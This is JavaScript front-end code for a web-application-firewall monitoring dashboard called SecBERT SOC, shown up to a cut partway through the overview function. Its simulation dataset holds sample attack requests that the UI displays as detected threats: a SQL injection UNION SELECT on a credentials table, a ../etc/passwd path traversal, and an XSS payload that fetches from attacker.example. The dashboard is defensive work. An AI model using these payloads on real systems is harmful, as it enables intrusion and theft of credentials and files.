const app = document.querySelector('#app');
const toast = document.querySelector('#toast');
const gateway = 'http://127.0.0.1:18080';
const filters = {period: '24h', q: '', ip: '', label: '', review: '', page: 1, scope: 'live', traffic: 'triage'};
const labels = {benign: 'Benign', confirmed_attack: 'Confirmed attack', false_positive: 'False positive'};

let account;
let viewToken = 0;
let blockPage = 1;
let blockDraft = null;
let waiting = false;
let toastTimer;
let detailPending = false;
let drawTraffic = null;
let activeDetail = null;
let neuralFrame = 0;
let simMode = false;

/* SVG Icon Library (CSP-clean inline vector graphics) */
const ICONS = {
  shieldCore: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><polygon points="12 2 21 7 21 17 12 22 3 17 3 7"></polygon><circle cx="12" cy="12" r="3.2"></circle><path d="M12 5.5v3.3M12 15.2v3.3M6.4 8.8l2.8 1.6M14.8 13.6l2.8 1.6M17.6 8.8l-2.8 1.6M9.2 13.6l-2.8 1.6"></path></svg>',
  overview: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="3" y="3" width="8" height="8" rx="2"></rect><rect x="13" y="3" width="8" height="5" rx="2"></rect><rect x="13" y="10" width="8" height="11" rx="2"></rect><rect x="3" y="13" width="8" height="8" rx="2"></rect></svg>',
  requests: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><polyline points="22 12 18 12 15 21 9 3 6 12 2 12"></polyline></svg>',
  blocks: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"></path><path d="M9.5 9.5l5 5M14.5 9.5l-5 5"></path></svg>',
  thresholds: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" aria-hidden="true"><path d="M3 6h4m4 0h10M3 12h10m4 0h4M3 18h6m4 0h8"></path><circle cx="9" cy="6" r="2"></circle><circle cx="15" cy="12" r="2"></circle><circle cx="11" cy="18" r="2"></circle></svg>',
  alert: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"></path><line x1="12" y1="9" x2="12" y2="13"></line><line x1="12" y1="17" x2="12.01" y2="17"></line></svg>',
  review: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M9 11l3 3L22 4"></path><path d="M21 12v7a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11"></path></svg>',
  logout: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" width="16" height="16" aria-hidden="true"><path d="M9 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h4"></path><polyline points="16 17 21 12 16 7"></polyline><line x1="21" y1="12" x2="9" y2="12"></line></svg>'
};

const escape = value => String(value ?? '').replace(/[&<>"']/g,
  char => ({'&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'})[char]);
const nice = value => String(value || '—').replaceAll('_', ' ');
const ACRONYMS = new Set(['sql', 'xss', 'http', 'ip', 'crs', 'lfi', 'waf', 'sqli', 'rce', 'api', 'id', 'utc']);
const titleCase = value => nice(value).replace(/\b[a-zA-Z0-9]+\b/g,
  word => ACRONYMS.has(word.toLowerCase()) ? word.toUpperCase() : word[0].toUpperCase() + word.slice(1));
const fmt = value => new Intl.NumberFormat().format(value ?? 0);
const DATE_LOCALE = 'en-US';
const dateTimeFormat = new Intl.DateTimeFormat(DATE_LOCALE, {
  month: 'short', day: 'numeric', hour: 'numeric', minute: '2-digit'
});
const timeFormat = new Intl.DateTimeFormat(DATE_LOCALE, {hour: 'numeric', minute: '2-digit'});
const dayFormat = new Intl.DateTimeFormat(DATE_LOCALE, {month: 'short', day: 'numeric'});
const thresholdPercent = new Intl.NumberFormat('en-US', {maximumFractionDigits: 2});
const date = value => value ? dateTimeFormat.format(new Date(value)) : '—';
const badge = (value, color = 'muted') => '<span class="badge ' + color + '">' + escape(value) + '</span>';
const nav = () => (location.hash.slice(1) || 'overview').split('/');
const isAdmin = () => account?.role === 'Admin';
const csrf = () => document.cookie.split('; ').find(item => item.startsWith('team14_soc_csrf='))?.split('=')[1] || '';

/* Built-in Non-Destructive Simulation Dataset (for UI preview when DB has 0 events) */
const simState = (() => {
  const now = Date.now();
  const iso = minsAgo => new Date(now - minsAgo * 60000).toISOString();
  return {
    mode: 'enforce',
    events: [
      {
        id: 'sim-sqli-942100',
        received: iso(3),
        ip: '203.0.113.42',
        method: 'POST',
        path: '/api/v1/auth/session',
        body_bytes: 148,
        action: 'blocked',
        reason: 'model_attack',
        http: 403,
        ms: 6,
        detector: 'real',
        detection: 'complete',
        flagged: true,
        verdict: null,
        gateway_mode: 'enforce',
        traffic: 'http',
        labels: ['sql_injection', 'authentication_bypass'],
        request_content: {
          version: 'HTTP/1.1',
          target: '/api/v1/auth/session?redirect=/admin/console',
          kind: 'json',
          body_cut: false,
          target_cut: false,
          headers: [
            ['Host', '127.0.0.1:18080'],
            ['User-Agent', 'Mozilla/5.0 (X11; Linux x86_64) SecurityScanner/4.2'],
            ['Content-Type', 'application/json'],
            ['X-Forwarded-For', '203.0.113.42']
          ],
          body: '{"username":"admin\' UNION SELECT token,secret_hash FROM staff_credentials--","password":"[REDACTED]"}'
        },
        evidence: {
          model: {
            status: 'complete',
            would_block: true,
            scores: [
              {label: 'sql_injection', probability: 0.986, threshold: 0.95, active: true},
              {label: 'authentication_bypass', probability: 0.874, threshold: 0.72, active: true},
              {label: 'command_injection', probability: 0.142, threshold: 0.65, active: false},
              {label: 'path_traversal', probability: 0.038, threshold: 0.68, active: false}
            ],
            concepts: {
              scores: [
                {name: 'waf_sqli_union_select', score: 0.964, threshold: 0.55},
                {name: 'waf_comment_truncation', score: 0.891, threshold: 0.50},
                {name: 'waf_lfi_dotdot', score: 0.062, threshold: 0.50}
              ]
            }
          },
          crs: {
            status: 'complete',
            would_block: true,
            hits: [
              {rule_id: '942100', name: 'SQL Injection Attack Detected via libinjection', field: 'ARGS:username'},
              {rule_id: '942190', name: 'Detects MSSQL code execution and information gathering attempts', field: 'ARGS:username'}
            ]
          }
        },
        reviews: []
      },
      {
        id: 'sim-lfi-930100',
        received: iso(11),
        ip: '198.51.100.19',
        method: 'GET',
        path: '/reports/download',
        body_bytes: 0,
        action: 'blocked',
        reason: 'model_attack',
        http: 403,
        ms: 5,
        detector: 'real',
        detection: 'complete',
        flagged: true,
        verdict: 'confirmed_attack',
        gateway_mode: 'enforce',
        traffic: 'http',
        labels: ['path_traversal'],
        request_content: {
          version: 'HTTP/1.1',
          target: '/reports/download?template=../../../../etc/passwd&format=raw',
          kind: 'empty',
          body_cut: false,
          target_cut: false,
          headers: [
            ['Host', '127.0.0.1:18080'],
            ['User-Agent', 'curl/8.7.1'],
            ['Accept', '*/*']
          ],
          body: ''
        },
        evidence: {
          model: {
            status: 'complete',
            would_block: true,
            scores: [
              {label: 'path_traversal', probability: 0.962, threshold: 0.68, active: true},
              {label: 'sql_injection', probability: 0.041, threshold: 0.95, active: false},
              {label: 'protocol_manipulation', probability: 0.312, threshold: 0.62, active: false}
            ],
            concepts: {
              scores: [
                {name: 'waf_lfi_dotdot', score: 0.978, threshold: 0.50},
                {name: 'waf_unix_sensitive_file', score: 0.941, threshold: 0.52}
              ]
            }
          },
          crs: {
            status: 'complete',
            would_block: true,
            hits: [
              {rule_id: '930100', name: 'Path Traversal Attack (/../)', field: 'ARGS:template'},
              {rule_id: '930120', name: 'OS File Access Attempt', field: 'ARGS:template'}
            ]
          }
        },
        reviews: [
          {verdict: 'confirmed_attack', notes: 'Classic dot-dot-slash traversal targeting /etc/passwd. Auto-quarantine verified.', created_at: iso(9), analyst__username: 'admin'}
        ]
      },
      {
        id: 'sim-xss-941100',
        received: iso(24),
        ip: '192.0.2.88',
        method: 'POST',
        path: '/demo/message',
        body_bytes: 94,
        action: 'forwarded',
        reason: '',
        http: 200,
        ms: 9,
        detector: 'real',
        detection: 'complete',
        flagged: true,
        verdict: null,
        gateway_mode: 'observe',
        traffic: 'http',
        labels: ['cross_site_scripting'],
        request_content: {
          version: 'HTTP/1.1',
          target: '/demo/message',
          kind: 'form',
          body_cut: false,
          target_cut: false,
          headers: [
            ['Host', '127.0.0.1:18080'],
            ['Content-Type', 'application/x-www-form-urlencoded'],
            ['User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)']
          ],
          body: 'message=%3Csvg+onload%3Dfetch%28%27https%3A%2F%2Fattacker.example%2Fbeacon%27%29%3E&channel=public'
        },
        evidence: {
          model: {
            status: 'complete',
            would_block: true,
            scores: [
              {label: 'cross_site_scripting', probability: 0.934, threshold: 0.70, active: true},
              {label: 'sql_injection', probability: 0.082, threshold: 0.95, active: false}
            ]
          },
          crs: {
            status: 'complete',
            would_block: true,
            hits: [
              {rule_id: '941100', name: 'XSS Attack Detected via libinjection', field: 'ARGS:message'}
            ]
          }
        },
        reviews: []
      },
      {
        id: 'sim-clean-200',
        received: iso(31),
        ip: '127.0.0.1',
        method: 'GET',
        path: '/demo/health',
        body_bytes: 0,
        action: 'forwarded',
        reason: '',
        http: 200,
        ms: 4,
        detector: 'real',
        detection: 'complete',
        flagged: false,
        verdict: 'benign',
        gateway_mode: 'enforce',
        traffic: 'http',
        labels: [],
        request_content: {
          version: 'HTTP/1.1',
          target: '/demo/health?probe=ready',
          kind: 'empty',
          body_cut: false,
          target_cut: false,
          headers: [
            ['Host', '127.0.0.1:18080'],
            ['Accept', 'application/json']
          ],
          body: ''
        },
        evidence: {
          model: {
            status: 'complete',
            would_block: false,
            scores: [
              {label: 'sql_injection', probability: 0.012, threshold: 0.95, active: false},
              {label: 'path_traversal', probability: 0.008, threshold: 0.68, active: false},
              {label: 'cross_site_scripting', probability: 0.015, threshold: 0.70, active: false}
            ]
          },
          crs: {status: 'complete', would_block: false, hits: []}
        },
        reviews: [
          {verdict: 'benign', notes: 'Routine health heartbeat.', created_at: iso(29), analyst__username: 'analyst'}
        ]
      },
      {
        id: 'sim-ipblock-403',
        received: iso(42),
        ip: '203.0.113.42',
        method: 'GET',
        path: '/api/v1/users/export',
        body_bytes: 0,
        action: 'blocked',
        reason: 'automatic_ip_block',
        http: 403,
        ms: 1,
        detector: 'real',
        detection: 'skipped',
        flagged: false,
        verdict: null,
        gateway_mode: 'enforce',
        traffic: 'http',
        labels: [],
        request_content: null,
        evidence: {},
        reviews: []
      }
    ],
    blocks: [
      {
        id: 901,
        ip: '203.0.113.42',
        reason: 'SecBERT: sql_injection, authentication_bypass',
        status: 'active',
        created: iso(3),
        expires: new Date(now + 7 * 60000).toISOString(),
        revoked: null,
        by: 'SecBERT (automatic)',
        request_id: 'sim-sqli-942100'
      },
      {
        id: 900,
        ip: '198.51.100.19',
        reason: 'SecBERT: path_traversal',
        status: 'expired',
        created: iso(25),
        expires: iso(15),
        revoked: null,
        by: 'SecBERT (automatic)',
        request_id: 'sim-lfi-930100'
      }
    ]
  };
})();

function simOverview() {
  const steps = filters.period === '1h' ? 24 : filters.period === '7d' ? 7 : 24;
  const stepMs = filters.period === '1h' ? 150000 : filters.period === '7d' ? 86400000 : 3600000;
  const waveReq = [14, 19, 16, 24, 38, 29, 22, 31, 47, 64, 52, 36, 28, 34, 41, 73, 58, 44, 39, 51, 86, 67, 49, 62];
  const waveAlt = [0, 1, 0, 2, 5, 2, 1, 2, 7, 12, 6, 2, 1, 3, 4, 14, 8, 3, 2, 6, 17, 9, 4, 8];
  const now = Date.now();
  const timeline = Array.from({length: steps}, (_, i) => ({
    time: new Date(now - (steps - 1 - i) * stepMs).toISOString(),
    requests: waveReq[i % waveReq.length],
    alerts: waveAlt[i % waveAlt.length]
  }));
  return {
    detector: 'real',
    mode: simState.mode,
    cleared_at: null,
    totals: {
      requests: 1024,
      alerts: 112,
      blocked: 89,
      pending: 18,
      unresolved: 2,
      average_ms: 6.4
    },
    timeline,
    categories: [
      {label: 'sql_injection', event__detector: 'real', count: 46},
      {label: 'path_traversal', event__detector: 'real', count: 29},
      {label: 'cross_site_scripting', event__detector: 'real', count: 21},
      {label: 'authentication_bypass', event__detector: 'real', count: 11},
      {label: 'command_injection', event__detector: 'real', count: 5}
    ],
    breakdown: [{detector: 'real', requests: 1024}],
    recent: simState.events,
    gateway,
    active_blocks: simState.blocks.filter(b => b.status === 'active').length
  };
}

function simEventsResponse() {
  let rows = [...simState.events];
  if (filters.q) {
    const q = filters.q.toLowerCase();
    rows = rows.filter(e => e.path.toLowerCase().includes(q) || e.method.toLowerCase() === q || e.ip.includes(q));
  }
  if (filters.ip) rows = rows.filter(e => e.ip === filters.ip.trim());
  if (filters.label) rows = rows.filter(e => e.labels.includes(filters.label));
  if (filters.review === 'pending') rows = rows.filter(e => e.flagged && !e.verdict);
  else if (filters.review) rows = rows.filter(e => e.verdict === filters.review);
  return {
    results: rows,
    page: 1,
    pages: 1,
    count: rows.length,
    labels: ['authentication_bypass', 'command_injection', 'cross_site_scripting', 'path_traversal', 'sql_injection'],
    cleared_at: null,
    history: filters.scope === 'history',
    hidden_socket_io: 0
  };
}

async function api(path, body) {
  if (simMode && !['login', 'logout', 'session', 'thresholds'].includes(path)) {
    if (path.startsWith('overview')) return simOverview();
    if (path === 'gateway-mode' && body) {
      simState.mode = body.mode;
      return {mode: simState.mode};
    }
    if (path.startsWith('events/') && path.endsWith('/reviews') && body) {
      const id = path.split('/')[1];
      const target = simState.events.find(e => e.id === id);
      if (target) {
        target.verdict = body.verdict;
        target.reviews.unshift({
          verdict: body.verdict,
          notes: (body.notes || '').trim(),
          created_at: new Date().toISOString(),
          analyst__username: account?.user || 'analyst'
        });
      }
      return {saved: true};
    }
    if (path.startsWith('events/')) {
      const id = decodeURIComponent(path.slice('events/'.length));
      const found = simState.events.find(e => e.id === id);
      if (found) {
        return {
          event: found,
          evidence: found.evidence,
          reviews: found.reviews,
          request_content: found.request_content
        };
      }
    }
    if (path.startsWith('events')) return simEventsResponse();
    if (path.startsWith('blocks/') && path.endsWith('/revoke')) {
      const id = Number(path.split('/')[1]);
      const found = simState.blocks.find(b => b.id === id);
      if (found) found.status = 'revoked';
      return {revoked: true};
    }
    if (path === 'blocks' && body) {
      simState.blocks.unshift({
        id: Date.now(),
        ip: body.ip,
        reason: body.reason,
        status: 'active',
        created: new Date().toISOString(),
        expires: new Date(Date.now() + body.minutes * 60000).toISOString(),
        revoked: null,
        by: account?.user || 'admin',
        request_id: body.request_id || null
      });
      return simState.blocks[0];
    }
    if (path.startsWith('blocks')) {
      return {
        results: simState.blocks,
        active: simState.blocks.filter(b => b.status === 'active').length,
        page: 1,
        pages: 1
      };
    }
  }

  const options = body === undefined ? (path === 'thresholds' ? {cache: 'no-store'} : {}) : {
    method: 'POST',
    headers: {'Content-Type': 'application/json', 'X-CSRFToken': csrf()},
    body: JSON.stringify(body)
  };
  const response = await fetch('/api/' + path, options);
  const result = await response.json().catch(() => ({}));
  if (!response.ok) {
    if (response.status === 401 && path !== 'login') {
      account = null;
      render();
    }
    throw Error(result.error || 'Request failed (' + response.status + ').');
  }
  return result;
}

function notify(message, failed = false) {
  toast.textContent = message;
  toast.className = failed ? 'visible failed' : 'visible';
  clearTimeout(toastTimer);
  toastTimer = setTimeout(() => { toast.className = ''; }, 4500);
}

function brand() {
  return '<div class="brand"><span class="brand-icon">' + ICONS.shieldCore +
    '</span><strong>SecBERT SOC</strong></div>';
}

function loginScreen() {
  return '<main class="login-wrap"><section class="login-side">' +
    '<canvas id="neural-canvas" aria-hidden="true"></canvas>' +
    '<div class="login-hero-top">' + brand() + '</div>' +
    '<div class="login-hero-copy">' +
    '<h1>HTTP threat monitoring</h1>' +
    '</div>' +
    '<div class="login-arch-grid">' +
    '<div class="arch-card"><strong>SecBERT Scoring</strong><small>HTTP attack probabilities and thresholds.</small></div>' +
    '<div class="arch-card"><strong>CRS + Concept Probes</strong><small>Rule matches and model evidence.</small></div>' +
    '<div class="arch-card"><strong>Gateway Enforcement</strong><small>Automatic request and source IP blocking.</small></div>' +
    '</div></section>' +
    '<section class="login-panel"><div class="login-card"><form id="login-form" class="form-stack">' +
    '<h2>Sign in</h2>' +
    '<label>Username<input name="username" autocomplete="username" required autofocus></label>' +
    '<label>Password<input type="password" name="password" autocomplete="current-password" required></label>' +
    '<button class="primary" type="submit">Sign in</button>' +
    '<p id="login-error" class="form-error" role="alert"></p>' +
    '</form>' +
    '</div></section></main>';
}

function mountLoginCanvas() {
  cancelAnimationFrame(neuralFrame);
  const canvas = document.querySelector('#neural-canvas');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const nodes = Array.from({length: 28}, (_, i) => ({
    x: (i * 97 % 100) / 100,
    y: (i * 53 % 100) / 100,
    vx: ((i % 2 ? 1 : -1) * (0.00018 + (i % 5) * 0.00005)),
    vy: ((i % 3 ? 1 : -1) * (0.00015 + (i % 4) * 0.00005)),
    r: 2 + (i % 3),
    accent: i % 7 === 0
  }));
  let pointer = null;
  let angle = 0;

  canvas.onpointermove = e => {
    const rect = canvas.getBoundingClientRect();
    pointer = {x: e.clientX - rect.left, y: e.clientY - rect.top};
  };
  canvas.onpointerleave = () => { pointer = null; };

  function step() {
    if (!document.body.contains(canvas)) return;
    const w = canvas.clientWidth;
    const h = canvas.clientHeight;
    const dpr = window.devicePixelRatio || 1;
    if (canvas.width !== Math.floor(w * dpr) || canvas.height !== Math.floor(h * dpr)) {
      canvas.width = Math.floor(w * dpr);
      canvas.height = Math.floor(h * dpr);
    }
    ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    ctx.clearRect(0, 0, w, h);

    const cx = w * 0.66;
    const cy = h * 0.46;
    const maxR = Math.min(w, h) * 0.42;

    /* Tactical Radar Rings */
    for (let ring = 1; ring <= 4; ring++) {
      ctx.beginPath();
      ctx.arc(cx, cy, (maxR / 4) * ring, 0, Math.PI * 2);
      ctx.strokeStyle = 'rgba(29, 78, 216, ' + (0.06 + ring * 0.02) + ')';
      ctx.lineWidth = 1;
      ctx.stroke();
    }

    /* Rotating Radar Sweep */
    angle += 0.008;
    const sweepGrad = ctx.createConicGradient(angle, cx, cy);
    sweepGrad.addColorStop(0, 'rgba(29, 78, 216, 0.12)');
    sweepGrad.addColorStop(0.14, 'rgba(29, 78, 216, 0.01)');
    sweepGrad.addColorStop(1, 'transparent');
    ctx.beginPath();
    ctx.moveTo(cx, cy);
    ctx.arc(cx, cy, maxR, 0, Math.PI * 2);
    ctx.fillStyle = sweepGrad;
    ctx.fill();

    /* Synaptic Node Mesh */
    const pts = nodes.map(n => {
      n.x += n.vx;
      n.y += n.vy;
      if (n.x < 0.04 || n.x > 0.96) n.vx *= -1;
      if (n.y < 0.05 || n.y > 0.95) n.vy *= -1;
      return {px: n.x * w, py: n.y * h, r: n.r, accent: n.accent};
    });

    for (let i = 0; i < pts.length; i++) {
      for (let j = i + 1; j < pts.length; j++) {
        const dx = pts[i].px - pts[j].px;
        const dy = pts[i].py - pts[j].py;
        const dist = Math.hypot(dx, dy);
        if (dist < 155) {
          const alpha = (1 - dist / 155) * 0.28;
          ctx.beginPath();
          ctx.moveTo(pts[i].px, pts[i].py);
          ctx.lineTo(pts[j].px, pts[j].py);
          ctx.strokeStyle = 'rgba(29, 78, 216, ' + alpha + ')';
          ctx.lineWidth = 1;
          ctx.stroke();
        }
      }
    }

    for (const p of pts) {
      if (pointer) {
        const pd = Math.hypot(p.px - pointer.x, p.py - pointer.y);
        if (pd < 150) {
          ctx.beginPath();
          ctx.moveTo(p.px, p.py);
          ctx.lineTo(pointer.x, pointer.y);
          ctx.strokeStyle = 'rgba(29, 78, 216, ' + ((1 - pd / 150) * 0.45) + ')';
          ctx.stroke();
        }
      }
      ctx.beginPath();
      ctx.arc(p.px, p.py, p.r, 0, Math.PI * 2);
      ctx.fillStyle = p.accent ? '#1d4ed8' : '#60a5fa';
      ctx.fill();
    }

    neuralFrame = requestAnimationFrame(step);
  }
  neuralFrame = requestAnimationFrame(step);
}

function shell(section) {
  const menu = [
    ['overview', 'Overview', ICONS.overview],
    ['requests', 'Requests', ICONS.requests],
    ['blocks', 'IP Management', ICONS.blocks]
  ];
  if (isAdmin()) menu.push(['thresholds', 'Thresholds', ICONS.thresholds]);
  return '<div class="shell"><aside class="sidebar">' + brand() +
    '<div class="nav-section-label">OPERATIONS DECK</div>' +
    '<nav aria-label="Main navigation">' +
    menu.map(([id, label, icon]) => '<a href="#' + id + '"' +
      (id === section ? ' class="selected" aria-current="page"' : '') +
      '>' + icon + '<span>' + label + '</span></a>').join('') +
    '</nav>' +
    '<div class="sidebar-telemetry">' +
    '<div class="telemetry-row"><span><i class="pulse-dot' + (simMode ? ' sim' : '') + '"></i>' +
    (simMode ? 'SIMULATION LENS' : 'LIVE TELEMETRY') + '</span><span>5S SYNC</span></div>' +
    '<button type="button" class="demo-toggle' + (simMode ? ' active' : '') + '" data-click="toggle-sim">' +
    '<span>' + (simMode ? '✦ Demo Data Active' : '◈ Preview Demo Data') + '</span>' +
    '<span>' + (simMode ? 'ON' : 'OFF') + '</span></button>' +
    '</div>' +
    '<div class="sidebar-bottom"><a class="external" href="' + gateway +
    '" target="_blank" rel="noopener"><span>Open test website</span><span>↗</span></a>' +
    '<div class="account"><span class="avatar">' + escape(account.user[0].toUpperCase()) + '</span><div><strong>' +
    escape(account.user) + '</strong><span class="role-chip">' + escape(account.role) +
    '</span></div><button class="icon-button" title="Sign out" aria-label="Sign out" data-click="logout">' +
    ICONS.logout + '</button></div></div></aside>' +
    '<main class="workspace"><div id="screen" aria-busy="true"><p class="loading">Synchronizing telemetry…</p></div></main></div>';
}

function simBanner() {
  if (!simMode || nav()[0] === 'thresholds') return '';
  return '<div class="sim-banner"><div><strong>✦ SIMULATION TELEMETRY PREVIEW</strong> · ' +
    'Displaying rich synthetic SecBERT &amp; OWASP CRS attack vectors for UI inspection. Local SQLite database is untouched.</div>' +
    '<button type="button" data-click="toggle-sim">Return to Live Stream</button></div>';
}

function head(title, controls = '') {
  return simBanner() + '<header class="page-head"><div><h1>' +
    title + '</h1></div>' +
    (controls ? '<div class="controls">' + controls + '</div>' : '') + '</header>';
}

function select(name, caption, options, chosen) {
  return '<label>' + caption + '<select name="' + name + '">' + options.map(([value, label]) =>
    '<option value="' + escape(value) + '"' + (String(chosen) === String(value) ? ' selected' : '') + '>' +
    escape(label) + '</option>').join('') + '</select></label>';
}

function periodSelect() {
  return select('period', 'Time range', [['1h', 'Last hour'], ['24h', 'Last 24 hours'], ['7d', 'Last 7 days']], filters.period);
}

function periodSegmented() {
  const opts = [['1h', '1H'], ['24h', '24H'], ['7d', '7D']];
  return '<div class="control-group"><span class="control-caption">Time Horizon</span><div class="segmented" role="group" aria-label="Time range">' +
    opts.map(([val, text]) => '<button type="button" data-click="set-period" data-period="' + val + '"' +
      (filters.period === val ? ' class="active"' : '') + '>' + text + '</button>').join('') + '</div></div>';
}

function gatewayModeControl(d) {
  if (isAdmin()) {
    return '<div class="control-group"><span class="control-caption">Gateway mode</span>' +
      '<div class="segmented" role="group" aria-label="Gateway mode">' +
      '<button type="button" data-click="set-mode" data-mode="observe"' +
      (d.mode === 'observe' ? ' class="active"' : '') + '>◉ Observe</button>' +
      '<button type="button" data-click="set-mode" data-mode="enforce"' +
      (d.mode === 'enforce' ? ' class="active-enforce"' : '') + '>⚡ Enforce</button>' +
      '</div></div>';
  }
  return '<div class="mode' + (d.mode === 'enforce' ? ' enforce' : '') + '"><i></i> ' + escape(titleCase(d.mode)) + ' mode</div>';
}

function methodChip(method) {
  const m = String(method || 'GET').toUpperCase();
  const cls = m === 'POST' ? ' post' : m === 'DELETE' ? ' delete' : (m === 'PUT' || m === 'PATCH') ? ' put' : '';
  return '<span class="method' + cls + '">' + escape(m) + '</span>';
}

function statusBadge(event) {
  if (event.detection === 'pending') return badge('Pending', 'warning');
  if (event.detection === 'skipped') return badge('Skipped');
  if (event.detection === 'disabled') return badge('Disabled');
  if (event.flagged) return badge('Suspicious', 'warning');
  return event.detection === 'complete' ? badge('Below threshold', 'ok') : badge('Unknown');
}

function actionBadge(event) {
  if (event.reason === 'manual_ip_block' || event.reason === 'automatic_ip_block') return badge('Blocked by IP list', 'danger');
  if (event.reason === 'model_attack') return badge('Blocked by SecBERT', 'danger');
  return badge(titleCase(event.action), event.action === 'blocked' || event.action === 'error' ? 'danger' :
    event.action === 'forwarded' ? 'ok' : 'muted');
}

function empty(message, offerDemo = false) {
  return '<div class="empty"><p>' + escape(message) + '</p>' +
    (offerDemo && !simMode ? '<div class="empty-cta"><button type="button" data-click="toggle-sim">✦ Preview Sample Cyber Telemetry</button></div>' : '') +
    '</div>';
}

function svgProgressBar(ratio, variant = '') {
  const width = Math.max(3, Math.min(200, Math.round(ratio * 200)));
  return '<svg class="vector-bar" viewBox="0 0 200 6" preserveAspectRatio="none" aria-hidden="true">' +
    '<rect x="0" y="0" width="200" height="6" rx="3" class="bar-track"></rect>' +
    '<rect x="0" y="0" width="' + width + '" height="6" rx="3" class="bar-fill' + (variant ? ' ' + variant : '') + '"></rect></svg>';
}

function postureDonut(totals) {
  const total = Math.max(1, totals.requests || 0);
  const circumference = 194.78;
  if (!totals.requests) {
    return '<div class="posture-ring-box"><svg class="ring-svg" viewBox="0 0 80 80" aria-hidden="true">' +
      '<circle cx="40" cy="40" r="31" class="ring-bg"></circle></svg>' +
      '<div class="ring-meta"><strong>0% Threat Ratio</strong>' +
      '<div class="ring-legend"><span><i class="c-ok"></i>Awaiting ingress traffic</span></div></div></div>';
  }
  const blockedLen = (totals.blocked / total) * circumference;
  const alertOnly = Math.max(0, totals.alerts - totals.blocked);
  const alertLen = (alertOnly / total) * circumference;
  const cleanCount = Math.max(0, totals.requests - Math.max(totals.alerts, totals.blocked));
  const cleanLen = (cleanCount / total) * circumference;
  const threatPct = ((Math.max(totals.alerts, totals.blocked) / total) * 100).toFixed(1);

  return '<div class="posture-ring-box">' +
    '<svg class="ring-svg" viewBox="0 0 80 80" aria-hidden="true">' +
    '<circle cx="40" cy="40" r="31" class="ring-bg"></circle>' +
    (cleanLen > 0 ? '<circle cx="40" cy="40" r="31" class="ring-clean" stroke-dasharray="' + cleanLen.toFixed(1) + ' ' + circumference + '" stroke-dashoffset="0"></circle>' : '') +
    (alertLen > 0 ? '<circle cx="40" cy="40" r="31" class="ring-alert" stroke-dasharray="' + alertLen.toFixed(1) + ' ' + circumference + '" stroke-dashoffset="-' + cleanLen.toFixed(1) + '"></circle>' : '') +
    (blockedLen > 0 ? '<circle cx="40" cy="40" r="31" class="ring-block" stroke-dasharray="' + blockedLen.toFixed(1) + ' ' + circumference + '" stroke-dashoffset="-' + (cleanLen + alertLen).toFixed(1) + '"></circle>' : '') +
    '</svg><div class="ring-meta"><strong>' + threatPct + '% Threat Signal</strong>' +
    '<div class="ring-legend">' +
    '<span><i class="c-ok"></i>' + fmt(cleanCount) + ' Clean</span>' +
    '<span><i class="c-warn"></i>' + fmt(totals.alerts) + ' Flagged</span>' +
    '<span><i class="c-err"></i>' + fmt(totals.blocked) + ' Blocked</span>' +
    '</div></div></div>';
}

function eventsTable(events) {
  if (!events.length) return empty('No requests match this view. Open the test website or enable Demo Data to inspect telemetry.', true);
  return '<div class="table-wrap"><table><thead><tr><th>Timestamp</th><th>HTTP Target</th><th>Source IP</th>' +
    '<th>Neural Scan</th><th>Gateway Action</th><th>Analyst Verdict</th></tr></thead><tbody>' +
    events.map(e => '<tr><td class="mono time">' + escape(date(e.received)) + '</td><td><a class="request-link" href="#requests/' +
      escape(e.id) + '">' + methodChip(e.method) + '<code>' + escape(e.path) +
      '</code><span class="row-arrow" aria-hidden="true">↗</span></a>' +
      (e.traffic === 'socketio' ? '<small>Socket.IO transport</small>' : '') +
      (e.labels.length ? '<div class="label-pills">' + e.labels.map(label => '<span class="micro-tag">' + escape(titleCase(label)) + '</span>').join('') + '</div>' : '') +
      '</td><td class="mono">' + escape(e.ip || 'Unknown') + '</td><td>' + statusBadge(e) +
      '</td><td>' + actionBadge(e) +
      (e.http ? '<small class="mono">HTTP ' + e.http + (e.ms != null ? ' · ' + e.ms + 'ms' : '') + '</small>' : '') + '</td><td>' +
      (e.verdict ? badge(labels[e.verdict], e.verdict === 'confirmed_attack' ? 'danger' : e.verdict === 'benign' ? 'ok' : 'info') :
        (e.flagged ? badge('Awaiting Triage', 'warning') : '<span class="mono">—</span>')) + '</td></tr>').join('') +
    '</tbody></table></div>';
}

function overviewScreen(d, controls = true) {
  const totalReq = Math.max(1, d.totals.requests || 0);
  const alertRate = d.totals.requests ? ((d.totals.alerts / totalReq) * 100).toFixed(1) + '% rate' : '0.0% rate';
  const blockRate = d.totals.requests ? ((d.totals.blocked / totalReq) * 100).toFixed(1) + '% mitigated' : 'Standby';
  const pendingNote = d.totals.pending ? 'Action required' : 'Queue clear';

  const posture = d.totals.blocked > 0 || d.totals.alerts >= 5
    ? ['POSTURE · ACTIVE MITIGATION', 'critical']
    : d.totals.alerts > 0
      ? ['POSTURE · ELEVATED TRIAGE', 'elevated']
      : ['POSTURE · NOMINAL', 'nominal'];

  const average = d.totals.average_ms;
